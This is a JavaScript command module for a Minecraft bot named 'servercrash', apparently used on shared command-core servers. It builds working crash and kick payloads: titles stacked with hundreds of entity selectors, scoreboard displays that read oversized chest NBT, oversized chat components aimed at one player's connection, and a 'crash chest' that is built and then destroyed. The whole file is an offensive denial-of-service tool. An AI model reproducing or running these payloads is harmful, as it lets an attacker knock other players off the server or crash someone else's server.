'use strict';

const {
    chestPosition,
    parseChestArgs,
    clampDoublings,
    buildCrashChest,
    chatKick,
    rememberedChatRefs,
    CHAT_SHOTS,
    targetedKick,
    SEED_LENGTH,
    BYTES_PER_CHAR
} = require('../crash');

const MAX_COMMAND_LENGTH = 32000;
const STEP_MS = 100;

const ENTITY_SELECTOR = '{"selector":"@e[limit=100]"}';
const TITLE_HEAD = 'title @a title {"text":"phantomSLAY","color":"#ffccee","extra":[';
const TITLE_TAIL = ']}';

const SCOREBOARD_OBJECTIVE = 'kickobj';
const SCOREBOARD_HOLDER = 'foo';
const DISPLAY_SELECTORS = 2;

const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

function titleSelectors({ count }) {
    const parts = new Array(count).fill(ENTITY_SELECTOR);
    return `${TITLE_HEAD}${parts.join(',')}${TITLE_TAIL}`;
}

const METHODS = {
    title: {
        description: 'title with stacked @e selectors (the example method)',
        defaultCount: 900,
        maxCount: 5000,
        build: titleSelectors
    },
    scoreboard: {
        description: 'sidebar display name reading the crash chest (build it with crashchest)',
        run: async ctx => {
            const numbers = ctx.args.slice(1, 4).map(value => parseInt(value, 10));
            const explicit = numbers.length === 3 && numbers.every(Number.isInteger);
            const position = explicit
                ? { x: numbers[0], y: numbers[1], z: numbers[2] }
                : ctx.bot.crashChest || chestPosition(ctx.bot);
            if (!position) {
                return ctx.reply(
                    `No chest yet: ${ctx.prefix}crashchest first, or ${ctx.prefix}servercrash scoreboard <x> <y> <z>.`
                );
            }

            const at = `${position.x} ${position.y} ${position.z}`;
            const refs = new Array(DISPLAY_SELECTORS).fill({ nbt: 'CustomName', block: at });
            const display = `scoreboard players display name ${SCOREBOARD_HOLDER} ${SCOREBOARD_OBJECTIVE} ` +
                JSON.stringify({ text: '', extra: refs });

            ctx.reply(`Scoreboard crash on ${at}: setting it up, then sending the payload.`);

            ctx.run(`scoreboard objectives remove ${SCOREBOARD_OBJECTIVE}`);
            await sleep(STEP_MS);
            ctx.run(`scoreboard objectives add ${SCOREBOARD_OBJECTIVE} dummy`);
            await sleep(STEP_MS);
            ctx.run(`scoreboard objectives setdisplay sidebar ${SCOREBOARD_OBJECTIVE}`);
            ctx.run(`scoreboard players set ${SCOREBOARD_HOLDER} ${SCOREBOARD_OBJECTIVE} 1`);
            await sleep(STEP_MS);

            ctx.run(display);
            return true;
        }
    },
    kick: {
        description: 'sidebar score display reading an oversized block; kicks every client (server-wide)',
        run: async ctx => {
            const numbers = ctx.args.slice(1, 4).map(value => parseInt(value, 10));
            const explicit = numbers.length === 3 && numbers.every(Number.isInteger);
            const position = explicit
                ? { x: numbers[0], y: numbers[1], z: numbers[2] }
                : ctx.bot.crashChest || chestPosition(ctx.bot);
            if (!position) {
                return ctx.reply(
                    `Usage: ${ctx.prefix}servercrash kick <x> <y> <z> (a block whose CustomName is over 8 MiB).`
                );
            }

            const at = `${position.x} ${position.y} ${position.z}`;
            const refs = new Array(DISPLAY_SELECTORS).fill({ nbt: 'CustomName', block: at });
            const display = `scoreboard players display name ${SCOREBOARD_HOLDER} ${SCOREBOARD_OBJECTIVE} ` +
                JSON.stringify({ text: '', extra: refs });

            ctx.reply(`Scoreboard broadcast on ${at}: setting it up, then sending the payload.`);

            ctx.run(`scoreboard objectives remove ${SCOREBOARD_OBJECTIVE}`);
            await sleep(STEP_MS);
            ctx.run(`scoreboard objectives add ${SCOREBOARD_OBJECTIVE} dummy`);
            await sleep(STEP_MS);
            ctx.run(`scoreboard objectives setdisplay sidebar ${SCOREBOARD_OBJECTIVE}`);
            ctx.run(`scoreboard players set ${SCOREBOARD_HOLDER} ${SCOREBOARD_OBJECTIVE} 1`);
            await sleep(STEP_MS);

            ctx.run(display);
            return true;
        }
    },
    pkick: {
        description: 'targeted kick: one player, the rest of the list untouched',
        run: async ctx => {
            const name = String(ctx.args[1] || '').trim();
            if (!name) return ctx.reply(`Usage: ${ctx.prefix}servercrash pkick <player> [count]`);

            const command = targetedKick(name, ctx.args[2]);
            if (!command) return ctx.reply(`Usage: ${ctx.prefix}servercrash pkick <player> [count]`);
            if (!ctx.run(command)) return ctx.reply('Core is not ready; the kick was not sent.');

            return ctx.reply(`Kick aimed at ${name}, that connection only.`);
        }
    },
    pkickbig: {
        description: 'targeted kick by oversized system chat, sized to what this server delivers',
        run: async ctx => {
            const name = String(ctx.args[1] || '').trim();
            if (!name) return ctx.reply(`Usage: ${ctx.prefix}servercrash pkickbig <player> [startRefs]`);

            const asked = parseInt(ctx.args[2], 10);
            const startRefs = Number.isFinite(asked) && asked > 0 ? asked : undefined;

            const remembered = startRefs ? 0 : rememberedChatRefs(ctx);
            ctx.reply(remembered
                ? `Kick aimed at ${name} by oversized chat: reusing the ${remembered}-ref size from the last kick...`
                : `Kick aimed at ${name} by oversized chat: sizing the payload on this connection...`);
            const result = await chatKick(ctx, name, startRefs ? { startRefs, knownRefs: 0 } : {});
            if (!result.ok) return ctx.reply(result.error);

            return ctx.reply(
                `Kick aimed at ${name}: ${result.refs} refs, ` +
                `~${(result.bytes / 1048576).toFixed(1)} MB component, ` +
                `${CHAT_SHOTS} shots${result.cached ? ' (remembered size)' : ''}, that connection only.`
            );
        }
    },
    destroy: {
        description: 'crash chest, then setblock it to air with destroy',
        run: async ctx => {
            const core = ctx.bot.core;
            if (!core || !core.ready) return ctx.reply('Core is not ready.');

            const parsed = parseChestArgs(ctx.args.slice(1));
            if (!parsed) {
                return ctx.reply(`Usage: ${ctx.prefix}servercrash destroy [x y z] [doublings]`);
            }

            const position = parsed.position || ctx.bot.crashChest || chestPosition(ctx.bot);
            if (!position) {
                return ctx.reply(
                    `No chest yet: ${ctx.prefix}crashchest first, or ` +
                    `${ctx.prefix}servercrash destroy <x> <y> <z>.`
                );
            }

            const doublings = clampDoublings(parsed.rest[0]);
            ctx.reply(`Building the crash chest at ${position.x} ${position.y} ${position.z} (x2^${doublings})...`);

            const built = await buildCrashChest(ctx, position, doublings);
            if (!built.ok) return ctx.reply(built.error);

            ctx.reply(
                `Crash chest at ${built.at}: ` +
                `${built.chars.toLocaleString()} chars ` +
                `(~${(built.chars * BYTES_PER_CHAR).toLocaleString()} bytes). Breaking it.`
            );
            if (!ctx.run(`setblock ${built.at} minecraft:air destroy`)) {
                return ctx.reply('The core could not break the chest.');
            }
            return true;
        }
    }
};

const DEFAULT_MAX_COUNT = 5000;

function fits(method, count) {
    return method.build({ count }).length <= MAX_COMMAND_LENGTH;
}

function fitCount(method, requested) {
    const ceiling = Math.max(1, Math.floor(Number(method.maxCount) || DEFAULT_MAX_COUNT));
    let count = Math.min(Math.max(1, Math.floor(requested)), ceiling);
    if (fits(method, count)) return count;

    let low = 1;
    let high = count;
    while (low < high) {
        const mid = Math.ceil((low + high) / 2);
        if (fits(method, mid)) low = mid;
        else high = mid - 1;
    }
    return low;
}

module.exports = {
    name: 'servercrash',
    aliases: ['crash', 'scr'],
    description: 'Run a server crash method (admin only)',
    usage: 'servercrash <method|list> [count]',
    level: 'admin',
    METHODS,

    hover: () => Object.entries(METHODS)
        .map(([name, method]) => `${name}: ${method.description || 'no description'}`)
        .join('\n'),

    async execute(ctx) {
        const names = Object.keys(METHODS);
        const label = String(ctx.args[0] || '').toLowerCase();

        if (!label || label === 'list' || label === 'methods') {
            return ctx.reply(
                `Methods: ${names.join(', ')} | usage: ${ctx.prefix}servercrash <method> [count]`
            );
        }

        const method = METHODS[label];
        if (!method) {
            return ctx.reply(`Unknown method "${label}". Methods: ${names.join(', ')}`);
        }

        if (typeof method.run === 'function') return method.run(ctx);

        const raw = ctx.args.length > 1 ? parseInt(ctx.args[1], 10) : method.defaultCount;
        const requested = Number.isFinite(raw) && raw > 0 ? raw : method.defaultCount;
        const count = fitCount(method, requested);
        const command = method.build({ count });

        if (!ctx.run(command)) {
            return ctx.reply(`Core is not ready; ${label} was not sent.`);
        }

        const clamped = count !== requested ? ` (clamped from ${requested} to fit one core command)` : '';
        return ctx.reply(`Boom: ${label} x${count}${clamped}.`);
    }
};
